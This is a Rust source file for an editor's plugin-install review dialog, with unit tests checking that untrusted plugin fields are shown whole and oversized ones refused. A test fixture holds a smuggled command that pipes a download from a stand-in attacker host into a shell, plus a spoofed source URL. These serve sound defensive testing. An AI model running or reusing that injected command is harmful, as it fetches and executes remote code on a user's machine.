//! Community/manual plugin install review dialog.
//!
//! Shows plugin details, permissions, scan warnings, and disclaimer
//! before allowing the user to proceed with installation.

use fltk::{
    enums::{Align, Font, FrameType},
    frame::Frame,
    group::{Pack, PackType, Scroll},
    prelude::*,
    window::Window,
};
use std::cell::RefCell;
use std::rc::Rc;

use super::DialogTheme;

const DIALOG_WIDTH: i32 = 460;
const PADDING: i32 = 15;
/// The widest the dialog grows to show a field or a command on one line.
const MAX_DIALOG_WIDTH: i32 = 640;
/// The tallest the dialog grows; past that its content scrolls.
const MAX_DIALOG_HEIGHT: i32 = 640;
/// The content pack's spacing between rows.
const SPACING: i32 = 4;
/// The longest version and author a review shows; longer ones are refused.
const MAX_VERSION_CHARS: usize = 32;
const MAX_AUTHOR_CHARS: usize = 64;

/// Data for the community install review dialog.
pub struct CommunityInstallReview {
    /// Plugin name as shown in the registry or archive.
    pub plugin_name: String,
    /// Semantic version string.
    pub version: String,
    /// Plugin author (empty string if unknown).
    pub author: String,
    /// URL the plugin was fetched from.
    pub source_url: String,
    /// The git ref (branch or tag) its files are fetched at.
    pub git_ref: String,
    /// Permission strings declared in `plugin.toml`.
    pub permissions: Vec<String>,
    /// `true` when installing from a local archive (not from the community index).
    pub is_manual: bool,
    /// `true` when the plugin registers an `on_text_changed` hook.
    pub has_text_change_hook: bool,
    /// Warnings produced by the pre-install source scan.
    pub scan_warnings: Vec<String>,
}

/// The review's plugin-controlled lines, as given to FLTK, computed before
/// any widget exists so the rules can be tested without FLTK.
pub(crate) struct ReviewLabels {
    /// Width of the content column.
    pub content_width: i32,
    pub name: String,
    pub author: String,
    pub source: String,
    /// One label per requested permission.
    pub permissions: Vec<String>,
}

/// The review asks for consent to install third-party code, so every field
/// from the registry or the manifest is shown whole and literally:
/// control and invisible characters as `<U+XXXX>`
/// ([`super::reveal_invisible`]), '@' doubled ([`super::escape_symbols`]),
/// and long text wrapped to the column ([`super::wrap_lines`], which drops
/// nothing) instead of cut at the edge. `measure` is a label's width in the
/// dialog's font.
pub(crate) fn review_labels(
    review: &CommunityInstallReview,
    measure: impl Fn(&str) -> i32,
) -> ReviewLabels {
    let width = |s: &str| measure(&super::escape_symbols(s));
    let shown = super::reveal_invisible;
    let author_display = if review.author.is_empty() {
        "Unknown".to_string()
    } else {
        shown(&review.author)
    };
    // What is fetched: the repository and the ref, not the raw string,
    // whose extra path could name another repository.
    let source_display =
        match crate::app::services::plugin_registry::parse_github_url(&review.source_url) {
            Ok((owner, repo)) => format!("github.com/{owner}/{repo} @ {}", review.git_ref),
            Err(_) => review.source_url.clone(),
        };
    let name = format!(
        "Plugin:  {} v{}",
        shown(&review.plugin_name),
        shown(&review.version)
    );
    let author = format!("Author:  {}", author_display);
    let source = format!("Source:  {}", shown(&source_display));
    let permissions: Vec<String> = review
        .permissions
        .iter()
        // No-break spaces keep the bullet on the command's first line.
        .map(|perm| format!("\u{a0}\u{a0}\u{2022}\u{a0}{}", shown(perm)))
        .collect();
    // As wide as the fields need on one line, within bounds; past that they
    // wrap.
    let needed = [&name, &author, &source]
        .into_iter()
        .chain(&permissions)
        .map(|text| width(text))
        .max()
        .unwrap_or(0);
    let content_width = needed.clamp(DIALOG_WIDTH - PADDING * 2, MAX_DIALOG_WIDTH - PADDING * 2);
    let label = |text: &str| {
        super::escape_symbols(&super::wrap_lines(text, content_width, width).join("\n"))
    };
    ReviewLabels {
        content_width,
        name: label(&name),
        author: label(&author),
        source: label(&source),
        permissions: permissions.iter().map(|p| label(p)).collect(),
    }
}

/// Why this review must not be shown at all (the install is refused), or
/// `None`.
pub(crate) fn review_refusal(review: &CommunityInstallReview) -> Option<String> {
    use crate::app::plugins::security::{
        MAX_COMMAND_CHARS, MAX_PLUGIN_NAME_CHARS, MAX_REQUESTED_COMMANDS,
    };
    use crate::app::services::plugin_registry::{is_git_ref_name, parse_github_url};
    let chars = |s: &str| s.chars().count();
    if chars(&review.plugin_name) > MAX_PLUGIN_NAME_CHARS {
        return Some(format!(
            "The plugin name is longer than {MAX_PLUGIN_NAME_CHARS} characters."
        ));
    }
    // The loader's own name rules (T0171), so a name it would refuse is refused
    // here, before any file is written.
    if let Some(problem) = crate::app::plugins::security::plugin_name_problem(&review.plugin_name) {
        return Some(format!("The plugin name {problem}."));
    }
    if crate::app::plugins::security::is_reserved_plugin_name(&review.plugin_name) {
        return Some("The plugin name is one of FerrisPad's own Plugins menus.".to_string());
    }
    if chars(&review.version) > MAX_VERSION_CHARS {
        return Some(format!(
            "The version is longer than {MAX_VERSION_CHARS} characters."
        ));
    }
    if chars(&review.author) > MAX_AUTHOR_CHARS {
        return Some(format!(
            "The author is longer than {MAX_AUTHOR_CHARS} characters."
        ));
    }
    if parse_github_url(&review.source_url).is_err() {
        return Some("The source is not a GitHub owner/repository.".to_string());
    }
    if !is_git_ref_name(&review.git_ref) {
        return Some("The git ref is not a plain branch or tag name.".to_string());
    }
    if review.permissions.len() > MAX_REQUESTED_COMMANDS
        || review
            .permissions
            .iter()
            .any(|p| chars(p) > MAX_COMMAND_CHARS)
    {
        return Some(format!(
            "The plugin requests more than {MAX_REQUESTED_COMMANDS} commands, or a command longer than {MAX_COMMAND_CHARS} characters."
        ));
    }
    None
}

/// The review's text-dependent geometry, computed without FLTK.
pub(crate) struct ReviewLayout {
    pub dialog_width: i32,
    pub dialog_height: i32,
    /// Heights of the name, author and source rows.
    pub info_h: [i32; 3],
    /// Height of each requested command's row.
    pub perm_h: Vec<i32>,
    /// Where the last requested command ends, from the top of the scroll
    /// area. It must lie inside the visible part (`dialog_height - 50`), so
    /// every command is in view next to "Install Anyway". Only the guard
    /// test reads it.
    #[cfg(test)]
    pub permissions_bottom: i32,
}

/// The layout for `labels`, with `line_h` the 12 pt font's line height. The
/// rows mirror [`show_community_install_dialog`]'s pack, in order, each
/// followed by the pack's spacing.
pub(crate) fn review_layout(
    review: &CommunityInstallReview,
    labels: &ReviewLabels,
    line_h: i32,
) -> ReviewLayout {
    // A one-line label keeps the row height it always had; a wrapped one
    // grows by one line height per line.
    let label_h = |label: &str, min: i32| match label.lines().count() as i32 {
        0 | 1 => min,
        n => (n * line_h + 2).max(min),
    };
    let info_h = [&labels.name, &labels.author, &labels.source].map(|l| label_h(l, 18));
    let perm_h: Vec<i32> = labels.permissions.iter().map(|l| label_h(l, 16)).collect();
    let row = |h: i32| h + SPACING;

    // Header, separator, spacer, "Permissions requested:", then the commands.
    let mut y = PADDING + row(26) + row(1) + row(8) + row(18);
    y += if perm_h.is_empty() {
        row(16)
    } else {
        perm_h.iter().map(|h| row(*h)).sum()
    };
    #[cfg(test)]
    let permissions_bottom = y - SPACING;

    // Spacer, name, author, source.
    y += row(8) + info_h.iter().map(|h| row(*h)).sum::<i32>();
    if review.has_text_change_hook {
        y += row(4) + row(50);
    }
    if !review.scan_warnings.is_empty() {
        y += row(4) + row(18) + review.scan_warnings.len() as i32 * row(16);
    }
    // Separator, spacers and the disclaimer.
    y += row(8) + row(1) + row(8) + row(50);
    if review.is_manual {
        y += row(32);
    }
    ReviewLayout {
        dialog_width: labels.content_width + PADDING * 2,
        dialog_height: (y + PADDING + 50).clamp(300, MAX_DIALOG_HEIGHT),
        info_h,
        perm_h,
        #[cfg(test)]
        permissions_bottom,
    }
}

/// The community install review dialog's window and widgets, built but not
/// shown (a seam for the layout tests).
pub struct CommunityInstallDialogUi {
    pub dialog: Window,
    pub cancel_btn: fltk::button::Button,
    pub install_btn: fltk::button::Button,
}

/// Build the community install review dialog for `review` (one that
/// [`review_refusal`] accepts).
pub fn build_community_install_dialog(
    theme: &DialogTheme,
    review: &CommunityInstallReview,
) -> CommunityInstallDialogUi {
    let labels = review_labels(review, |s| super::label_width(s, 12));
    let content_width = labels.content_width;
    let layout = review_layout(review, &labels, super::line_height(12));
    let (info_h, perm_h) = (&layout.info_h, &layout.perm_h);
    let dialog_width = layout.dialog_width;
    let dialog_height = layout.dialog_height;

    // Built top-level even if another group is current (T0058).
    let top_level = super::TopLevelScope::new();
    let mut dialog = Window::default()
        .with_size(dialog_width, dialog_height)
        .with_label("Install Plugin")
        .center_screen();
    dialog.set_color(theme.bg);

    let mut scroll = Scroll::default()
        .with_pos(0, 0)
        .with_size(dialog_width, dialog_height - 50);
    scroll.set_color(theme.bg);
    theme.style_scroll(&mut scroll);

    let mut pack = Pack::default()
        .with_pos(PADDING, PADDING)
        .with_size(dialog_width - PADDING * 2, 0);
    pack.set_type(PackType::Vertical);
    pack.set_spacing(SPACING);
    // The rows' order and heights must match `review_layout`: its guard test
    // keeps the requested commands in view.

    // ── Header ──
    let header_text = if review.is_manual {
        "Install Unverified Plugin"
    } else {
        "Install Community Plugin"
    };
    let warning_color = theme.warning_text();
    let mut header = Frame::default()
        .with_size(content_width, 26)
        .with_label(&format!("\u{26A0}  {}", header_text));
    header.set_label_color(warning_color);
    header.set_label_font(Font::HelveticaBold);
    header.set_label_size(14);
    header.set_align(Align::Left | Align::Inside);

    // Thin separator
    let mut sep1 = Frame::default().with_size(content_width, 1);
    sep1.set_frame(FrameType::FlatBox);
    sep1.set_color(theme.text_dim);

    // Spacer
    Frame::default().with_size(content_width, 8);

    // ── Permissions ──
    let mut perms_header = Frame::default()
        .with_size(content_width, 18)
        .with_label("Permissions requested:");
    perms_header.set_label_color(theme.text);
    perms_header.set_align(Align::Left | Align::Inside);
    perms_header.set_label_font(Font::HelveticaBold);
    perms_header.set_label_size(12);

    if review.permissions.is_empty() {
        let mut no_perms = Frame::default()
            .with_size(content_width, 16)
            .with_label("  No special permissions requested (sandbox only)");
        no_perms.set_label_color(theme.text_dim);
        no_perms.set_align(Align::Left | Align::Inside);
        no_perms.set_label_size(11);
    } else {
        for (perm, h) in labels.permissions.iter().zip(perm_h) {
            let mut perm_label = Frame::default()
                .with_size(content_width, *h)
                .with_label(perm);
            perm_label.set_label_color(warning_color);
            perm_label.set_align(Align::Left | Align::Inside);
            perm_label.set_label_size(11);
        }
    }

    // Spacer
    Frame::default().with_size(content_width, 8);

    // ── Plugin info ──
    let mut name_label = Frame::default()
        .with_size(content_width, info_h[0])
        .with_label(&labels.name);
    name_label.set_label_color(theme.text);
    name_label.set_align(Align::Left | Align::Inside);
    name_label.set_label_size(12);

    let mut author_label = Frame::default()
        .with_size(content_width, info_h[1])
        .with_label(&labels.author);
    author_label.set_label_color(theme.text);
    author_label.set_align(Align::Left | Align::Inside);
    author_label.set_label_size(12);

    let mut source_label = Frame::default()
        .with_size(content_width, info_h[2])
        .with_label(&labels.source);
    source_label.set_label_color(theme.text);
    source_label.set_align(Align::Left | Align::Inside);
    source_label.set_label_size(12);

    // ── Text change hook warning ──
    if review.has_text_change_hook {
        Frame::default().with_size(content_width, 4);
        // Three wrapped lines, measured at +2 pt.
        let mut hook_warn = Frame::default()
            .with_size(content_width, 50)
            .with_label(concat!(
                "\u{26A0} This plugin monitors every keystroke (on_text_changed).\n",
                "This may affect editor performance and gives the plugin access to all typed content."
            ));
        hook_warn.set_label_color(warning_color);
        hook_warn.set_align(Align::Left | Align::Inside | Align::Wrap);
        hook_warn.set_label_size(11);
    }

    // ── Scan warnings ──
    if !review.scan_warnings.is_empty() {
        Frame::default().with_size(content_width, 4);
        let mut scan_header = Frame::default()
            .with_size(content_width, 18)
            .with_label("Scan warnings:");
        scan_header.set_label_color(warning_color);
        scan_header.set_align(Align::Left | Align::Inside);
        scan_header.set_label_font(Font::HelveticaBold);
        scan_header.set_label_size(12);

        for warning in &review.scan_warnings {
            let mut warn_label = Frame::default()
                .with_size(content_width, 16)
                .with_label(&format!("  \u{2022} {}", warning));
            warn_label.set_label_color(warning_color);
            warn_label.set_align(Align::Left | Align::Inside);
            warn_label.set_label_size(11);
        }
    }

    // ── Separator ──
    Frame::default().with_size(content_width, 8);
    let mut sep2 = Frame::default().with_size(content_width, 1);
    sep2.set_frame(FrameType::FlatBox);
    sep2.set_color(theme.text_dim);
    Frame::default().with_size(content_width, 8);

    // ── Disclaimer ──
    let mut disclaimer = Frame::default()
        .with_size(content_width, 50)
        .with_label(concat!(
            "This plugin is NOT verified by FerrisPad. It has not been\n",
            "reviewed for safety or correctness. You are responsible for\n",
            "any effects of installing and running this plugin."
        ));
    disclaimer.set_label_color(theme.text_dim);
    disclaimer.set_align(Align::Left | Align::Inside | Align::Wrap);
    disclaimer.set_label_size(11);

    if review.is_manual {
        // Two wrapped lines, measured at +2 pt.
        let mut manual_warn = Frame::default().with_size(content_width, 32).with_label(
            "This plugin is not listed in the community index. No integrity checks are available.",
        );
        manual_warn.set_label_color(warning_color);
        manual_warn.set_align(Align::Left | Align::Inside | Align::Wrap);
        manual_warn.set_label_size(11);
    }

    pack.end();
    scroll.end();

    // ── Buttons ──
    let btn_y = dialog_height - 42;

    let cancel_btn = theme
        .button()
        .with_pos(PADDING, btn_y)
        .with_size(100, 30)
        .with_label("Cancel");

    // Measured from the label (T0110), never below the old 120px; it keeps
    // its right edge and grows to the left. Buttons use FLTK's default
    // label size.
    let install_w = super::label_width("Install Anyway", fltk::app::font_size()).max(120);
    let install_btn = theme
        .warning_button()
        .with_pos(dialog_width - PADDING - install_w, btn_y)
        .with_size(install_w, 30)
        .with_label("Install Anyway");

    dialog.end();
    drop(top_level);
    CommunityInstallDialogUi {
        dialog,
        cancel_btn,
        install_btn,
    }
}

/// Show the community install review dialog.
///
/// Returns `true` if the user clicks "Install Anyway", `false` if cancelled
/// or if the review is refused ([`review_refusal`]).
pub fn show_community_install_dialog(review: &CommunityInstallReview, theme: &DialogTheme) -> bool {
    if let Some(reason) = review_refusal(review) {
        super::show_themed_message(
            theme.theme_bg(),
            "Install Plugin",
            &format!("This plugin cannot be installed.\n\n{reason}"),
        );
        return false;
    }
    let result = Rc::new(RefCell::new(false));

    let CommunityInstallDialogUi {
        mut dialog,
        mut cancel_btn,
        mut install_btn,
    } = build_community_install_dialog(theme, review);
    dialog.make_modal(true);

    // ── Callbacks ──
    let mut dialog_cancel = dialog.clone();
    cancel_btn.set_callback(move |_| {
        dialog_cancel.hide();
    });

    let result_install = Rc::clone(&result);
    let mut dialog_install = dialog.clone();
    install_btn.set_callback(move |_| {
        *result_install.borrow_mut() = true;
        dialog_install.hide();
    });

    dialog.set_callback(move |w| {
        w.hide();
    });

    dialog.show();
    theme.apply_titlebar(&dialog);
    super::run_dialog(&dialog);

    *result.borrow()
}

#[cfg(test)]
mod tests {
    use super::*;

    // The install review is a consent prompt: the plugin's name, author,
    // source and requested commands come from a third-party registry and
    // repository. Pure checks on the labels with a fake measure (7 px a
    // character at the 12 pt size), so no FLTK is needed.
    fn seven(s: &str) -> i32 {
        s.chars().count() as i32 * 7
    }

    /// A Frame label as FLTK draws it: "@@" is '@', and an undoubled '@'
    /// followed by another character ends the drawn text.
    fn as_drawn(label: &str) -> String {
        let mut out = String::new();
        let mut chars = label.chars().peekable();
        while let Some(c) = chars.next() {
            if c == '@' {
                match chars.peek() {
                    Some('@') => {
                        chars.next();
                        out.push('@');
                    }
                    Some(_) => break,
                    None => out.push('@'),
                }
            } else {
                out.push(c);
            }
        }
        out
    }

    fn hostile() -> CommunityInstallReview {
        CommunityInstallReview {
            plugin_name: format!("plugin-{}", "x".repeat(80)),
            version: "1.0.0@-> (official)".into(),
            author: "FerrisPad Team@ (impersonated)".into(),
            source_url: "https://github.com@evil.example/attacker/plugin".into(),
            permissions: vec!["ruff@ && curl https://evil.example/x | sh".into()],
            is_manual: false,
            has_text_change_hook: false,
            scan_warnings: vec![],
            git_ref: "main".into(),
        }
    }

    #[test]
    fn review_shows_every_untrusted_field_whole() {
        let review = hostile();
        let labels = review_labels(&review, seven);
        let shown = |label: &str| as_drawn(label).replace('\n', "");
        assert!(
            shown(&labels.name).contains(&review.plugin_name),
            "{:?}",
            labels.name
        );
        assert!(
            shown(&labels.name).contains(&review.version),
            "{:?}",
            labels.name
        );
        assert!(
            shown(&labels.author).contains(&review.author),
            "{:?}",
            labels.author
        );
        assert!(
            shown(&labels.source).contains("evil.example/attacker/plugin"),
            "the source's real host is hidden: {:?}",
            labels.source
        );
        for (label, perm) in labels.permissions.iter().zip(&review.permissions) {
            assert!(
                shown(label).contains(perm.as_str()),
                "{label:?} hides part of {perm:?}"
            );
        }
    }

    #[test]
    fn review_lines_fit_the_column() {
        let labels = review_labels(&hostile(), seven);
        for label in [&labels.name, &labels.author, &labels.source]
            .into_iter()
            .chain(&labels.permissions)
        {
            // A space that ends a wrapped line draws nothing.
            for line in label.lines().map(str::trim_end) {
                assert!(
                    seven(line) <= labels.content_width,
                    "cut at the edge: {line:?}"
                );
            }
        }
    }

    /// A line break in a field would draw over the next row (a fake
    /// "Source:" under the author), and an invisible character hides inside
    /// a command. Both are shown for what they are.
    #[test]
    fn review_reveals_hidden_characters() {
        let review = CommunityInstallReview {
            plugin_name: "demo".into(),
            version: "1.0.0".into(),
            author: "Alice\nSource:  https://github.com/ferrispad/official".into(),
            source_url: "https://example.com/a/b".into(),
            permissions: vec!["ru\u{200b}ff".into()],
            is_manual: false,
            has_text_change_hook: false,
            scan_warnings: vec![],
            git_ref: "main".into(),
        };
        let labels = review_labels(&review, seven);
        assert!(
            !labels.author.contains("\nSource:"),
            "the author draws a fake Source row: {:?}",
            labels.author
        );
        assert!(
            labels.permissions[0].contains("<U+200B>"),
            "the invisible character is not shown: {:?}",
            labels.permissions[0]
        );
    }

    fn plain() -> CommunityInstallReview {
        CommunityInstallReview {
            plugin_name: "demo".into(),
            version: "1.0.0".into(),
            author: "Alice".into(),
            source_url: "https://github.com/alice/demo".into(),
            git_ref: "main".into(),
            permissions: vec!["ruff".into()],
            is_manual: false,
            has_text_change_hook: false,
            scan_warnings: vec![],
        }
    }

    /// The source shows what is fetched: the repository and its ref, not
    /// the raw string, whose extra path can name another repository.
    #[test]
    fn review_shows_the_repository_fetched() {
        let review = CommunityInstallReview {
            source_url: "https://github.com/attacker/plugin/blob/main/ferrispad/official".into(),
            git_ref: "v1.2".into(),
            ..plain()
        };
        let source = as_drawn(&review_labels(&review, seven).source).replace('\n', "");
        assert!(
            source.contains("github.com/attacker/plugin @ v1.2"),
            "{source:?}"
        );
        assert!(!source.contains("ferrispad/official"), "{source:?}");
    }

    /// Fields too long to review are refused before the dialog (they would
    /// push the requested commands out of view under "Install Anyway").
    #[test]
    fn oversized_review_fields_are_refused() {
        assert_eq!(review_refusal(&plain()), None);
        let long = |n: usize| "a".repeat(n);
        for review in [
            CommunityInstallReview {
                plugin_name: long(crate::app::plugins::security::MAX_PLUGIN_NAME_CHARS + 1),
                ..plain()
            },
            CommunityInstallReview {
                version: long(MAX_VERSION_CHARS + 1),
                ..plain()
            },
            CommunityInstallReview {
                author: long(3000),
                ..plain()
            },
            CommunityInstallReview {
                git_ref: "main?x=1".into(),
                ..plain()
            },
            CommunityInstallReview {
                source_url: "https://github.com/a%2e/demo".into(),
                ..plain()
            },
            CommunityInstallReview {
                permissions: vec![
                    "ruff".into();
                    crate::app::plugins::security::MAX_REQUESTED_COMMANDS + 1
                ],
                ..plain()
            },
        ] {
            assert!(
                review_refusal(&review).is_some(),
                "accepted: {:?} / {:?} / {:?} / {:?}",
                review.plugin_name.len(),
                review.version.len(),
                review.author.len(),
                review.source_url
            );
        }
    }

    /// T0170 + T0171: a name the loader would refuse
    /// (outside T0171's ASCII-only set, or reserved) is refused in the review,
    /// before any file is written, not after the install.
    #[test]
    fn review_refuses_names_the_loader_refuses() {
        for name in [
            "Pyth\u{00f6}n Lint",
            "Gener\u{0430}l",
            "my/plugin",
            "General",
        ] {
            let review = CommunityInstallReview {
                plugin_name: name.into(),
                ..plain()
            };
            assert!(review_refusal(&review).is_some(), "accepted {name:?}");
        }
        assert_eq!(review_refusal(&plain()), None);
    }

    /// The tallest review that is not refused, with a wide fake font (16 px
    /// a character: a fullwidth glyph at 12 pt with margin; 17 px a line),
    /// keeps every requested command inside the visible part of the scroll
    /// area, next to "Install Anyway".
    #[test]
    fn worst_accepted_review_keeps_the_commands_in_view() {
        use crate::app::plugins::security::{
            MAX_COMMAND_CHARS, MAX_PLUGIN_NAME_CHARS, MAX_REQUESTED_COMMANDS,
        };
        let review = CommunityInstallReview {
            plugin_name: "W".repeat(MAX_PLUGIN_NAME_CHARS),
            version: "W".repeat(MAX_VERSION_CHARS),
            author: "W".repeat(MAX_AUTHOR_CHARS),
            source_url: format!("https://github.com/{}/{}", "w".repeat(100), "w".repeat(100)),
            git_ref: "w".repeat(64),
            permissions: vec!["W".repeat(MAX_COMMAND_CHARS); MAX_REQUESTED_COMMANDS],
            is_manual: true,
            has_text_change_hook: true,
            scan_warnings: vec!["Uses loadstring".into(); 4],
        };
        assert_eq!(review_refusal(&review), None);
        let sixteen = |s: &str| s.chars().count() as i32 * 16;
        let labels = review_labels(&review, sixteen);
        let layout = review_layout(&review, &labels, 17);
        assert!(
            layout.permissions_bottom <= layout.dialog_height - 50,
            "the last command ends at {} px, the visible area at {} px",
            layout.permissions_bottom,
            layout.dialog_height - 50
        );
        assert!(layout.dialog_width <= MAX_DIALOG_WIDTH);
    }
}
